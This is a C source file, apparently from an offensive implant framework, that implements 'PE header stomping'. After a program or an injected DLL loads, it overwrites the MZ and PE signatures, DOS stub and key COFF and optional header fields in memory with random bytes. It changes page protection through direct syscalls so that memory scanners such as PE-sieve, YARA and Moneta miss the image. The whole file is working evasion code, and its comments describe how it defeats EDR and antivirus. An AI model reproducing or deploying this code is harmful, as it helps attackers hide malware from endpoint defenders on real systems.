/**
 * PE Header Stomper — Anti-Memory-Scanner Evasion
 *
 * Memory scanners like YARA rules, PE-sieve, and Moneta detect
 * in-memory PE images by scanning for the MZ/PE signature bytes.
 * This module overwrites those magic bytes with random data after
 * the PE has been loaded, making the image invisible to scanners.
 *
 * Technique origin: emp3r0r's ELF header stomping (elf_loader.c),
 * adapted for Windows PE format with direct syscall support.
 *
 * What we stomp:
 *   - Bytes 0x00-0x01: "MZ" DOS header magic (0x5A4D)
 *   - e_lfanew offset: "PE\0\0" signature (0x00004550)
 *   - DOS stub (bytes 0x02-0x3F): randomized
 *   - Optional: Rich header (between DOS stub and PE header)
 *
 * EDR/AV Impact:
 *   - PE-sieve: Cannot identify unbacked PE images in memory
 *   - YARA: Rules matching "MZ" or "PE\0\0" headers will miss
 *   - Moneta: Reduces confidence in memory region classification
 *   - ETW MemoryImageLoad: Image already loaded, stomp is post-load
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <string.h>

/* ---- Forward declarations for direct syscall support ---- */
extern NTSTATUS direct_NtProtectVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
    ULONG NewProtect, PULONG OldProtect);

/* ---- Constants ---- */
#define STOMP_RANDOM_SIZE 64     /* Bytes of random data to overwrite DOS header */
#define PE_SIG_SIZE       4      /* "PE\0\0" */
#define MZ_SIG_SIZE       2      /* "MZ" */

/* ---- Minimal CSPRNG using RtlGenRandom ---- */
typedef BOOLEAN (WINAPI *RtlGenRandomFunc)(PVOID, ULONG);

static void stomp_get_random(unsigned char* buf, int size) {
    HMODULE hAdvapi = GetModuleHandleA("advapi32.dll");
    if (!hAdvapi) hAdvapi = LoadLibraryA("advapi32.dll");
    if (hAdvapi) {
        /* RtlGenRandom is exported as "SystemFunction036".
         * Suppress -Wcast-function-type: FARPROC cast is the standard
         * Windows GetProcAddress idiom and is always required here. */
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wcast-function-type"
        RtlGenRandomFunc pRtlGenRandom =
            (RtlGenRandomFunc)GetProcAddress(hAdvapi, "SystemFunction036");
#pragma GCC diagnostic pop
        if (pRtlGenRandom) {
            pRtlGenRandom(buf, size);
            return;
        }
    }
    /* Fallback: XOR-based PRNG from stack noise + tick count */
    DWORD seed = GetTickCount() ^ (DWORD)(ULONG_PTR)buf;
    for (int i = 0; i < size; i++) {
        seed = seed * 1103515245 + 12345;
        buf[i] = (unsigned char)((seed >> 16) & 0xFF);
    }
}

/**
 * Stomp the PE header of the current process image.
 *
 * Overwrites MZ magic, DOS stub, PE signature, and optionally the
 * Rich header with random bytes. The PE is already fully loaded
 * into memory by the Windows loader, so these bytes serve no
 * runtime purpose — they only help memory scanners identify us.
 *
 * Returns:
 *   0 = success
 *  -1 = failed to get module base
 *  -2 = failed to change memory protection
 *  -3 = invalid PE structure
 */
int stomp_pe_header_self(void) {
    /* Get our own image base */
    HMODULE hSelf = GetModuleHandleA(NULL);
    if (!hSelf) return -1;

    unsigned char* base = (unsigned char*)hSelf;

    /* Validate we have a PE before stomping */
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != 0x5A4D) return -3;  /* Not a PE */

    DWORD pe_offset = dos->e_lfanew;
    if (pe_offset == 0 || pe_offset > 0x1000) return -3; /* Suspicious offset */

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + pe_offset);
    if (nt->Signature != 0x00004550) return -3; /* Not PE\0\0 */

    /* Calculate total header region to stomp */
    DWORD header_size = nt->OptionalHeader.SizeOfHeaders;
    if (header_size == 0) header_size = 0x1000;  /* Default to one page */

    /* Change protection to RW (try direct syscall first, fallback to VirtualProtect) */
    PVOID protect_base = (PVOID)base;
    SIZE_T protect_size = (SIZE_T)header_size;
    ULONG old_protect = 0;
    NTSTATUS status;
    int used_direct = 0;

    HANDLE current_process = (HANDLE)-1;
    status = direct_NtProtectVirtualMemory(
        current_process, &protect_base, &protect_size,
        PAGE_READWRITE, &old_protect);

    if (status == 0) {
        used_direct = 1;
    } else {
        /* Fallback to Win32 API */
        if (!VirtualProtect(base, header_size, PAGE_READWRITE, (DWORD*)&old_protect))
            return -2;
    }

    /* === STOMP PHASE === */

    unsigned char random_buf[256];
    stomp_get_random(random_buf, sizeof(random_buf));

    /* 1. Wipe MZ magic (bytes 0-1) */
    base[0] = random_buf[0];
    base[1] = random_buf[1];

    /* 2. Wipe DOS stub (bytes 2 to e_lfanew-1) */
    DWORD dos_stub_size = pe_offset - 2;
    if (dos_stub_size > 0 && dos_stub_size < sizeof(random_buf)) {
        memcpy(base + 2, random_buf + 2, dos_stub_size);
    } else if (dos_stub_size > 0) {
        /* Large DOS stub: fill in chunks */
        for (DWORD i = 2; i < pe_offset; i++) {
            base[i] = random_buf[i % sizeof(random_buf)];
        }
    }

    /* 3. Wipe PE signature (4 bytes at e_lfanew) */
    stomp_get_random(base + pe_offset, PE_SIG_SIZE);

    /* 4. Wipe COFF header fields that scanners check */
    /*    (Machine, TimeDateStamp, Characteristics) */
    /*    Keep SizeOfOptionalHeader valid for potential runtime use */
    stomp_get_random(base + pe_offset + 4, 4);  /* Machine + NumberOfSections */
    stomp_get_random(base + pe_offset + 8, 4);  /* TimeDateStamp */

    /* 5. Wipe Optional Header magic (PE32/PE32+) */
    stomp_get_random(base + pe_offset + 24, 2);  /* Magic field */

    /* Restore original protection */
    protect_base = (PVOID)base;
    protect_size = (SIZE_T)header_size;

    if (used_direct) {
        ULONG dummy;
        direct_NtProtectVirtualMemory(
            current_process, &protect_base, &protect_size,
            old_protect, &dummy);
    } else {
        DWORD dummy;
        VirtualProtect(base, header_size, old_protect, &dummy);
    }

    return 0;
}

/**
 * Stomp the PE header of an arbitrary module loaded in this process.
 * Useful for stomping injected DLLs or reflectively loaded PEs.
 *
 * Parameters:
 *   module_base - Base address of the loaded PE image
 *
 * Returns: same as stomp_pe_header_self()
 */
int stomp_pe_header_module(void* module_base) {
    if (!module_base) return -1;

    unsigned char* base = (unsigned char*)module_base;

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != 0x5A4D) return -3;

    DWORD pe_offset = dos->e_lfanew;
    if (pe_offset == 0 || pe_offset > 0x1000) return -3;

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + pe_offset);
    if (nt->Signature != 0x00004550) return -3;

    DWORD header_size = nt->OptionalHeader.SizeOfHeaders;
    if (header_size == 0) header_size = 0x1000;

    DWORD old_protect = 0;
    if (!VirtualProtect(base, header_size, PAGE_READWRITE, &old_protect))
        return -2;

    unsigned char random_buf[16];
    stomp_get_random(random_buf, sizeof(random_buf));

    /* Wipe MZ + PE signature */
    base[0] = random_buf[0];
    base[1] = random_buf[1];
    stomp_get_random(base + pe_offset, PE_SIG_SIZE);
    stomp_get_random(base + pe_offset + 4, 4);
    stomp_get_random(base + pe_offset + 8, 4);
    stomp_get_random(base + pe_offset + 24, 2);

    DWORD dummy;
    VirtualProtect(base, header_size, old_protect, &dummy);

    return 0;
}

/**
 * Check if the current module's PE header has been stomped.
 * Returns 1 if stomped (MZ signature gone), 0 if intact.
 */
int is_header_stomped(void) {
    HMODULE hSelf = GetModuleHandleA(NULL);
    if (!hSelf) return 0;
    unsigned char* base = (unsigned char*)hSelf;
    return (base[0] != 'M' || base[1] != 'Z') ? 1 : 0;
}

#else
/* Non-Windows stubs */
int stomp_pe_header_self(void)            { return 0; }
int stomp_pe_header_module(void* base)    { (void)base; return 0; }
int is_header_stomped(void)               { return 0; }
#endif
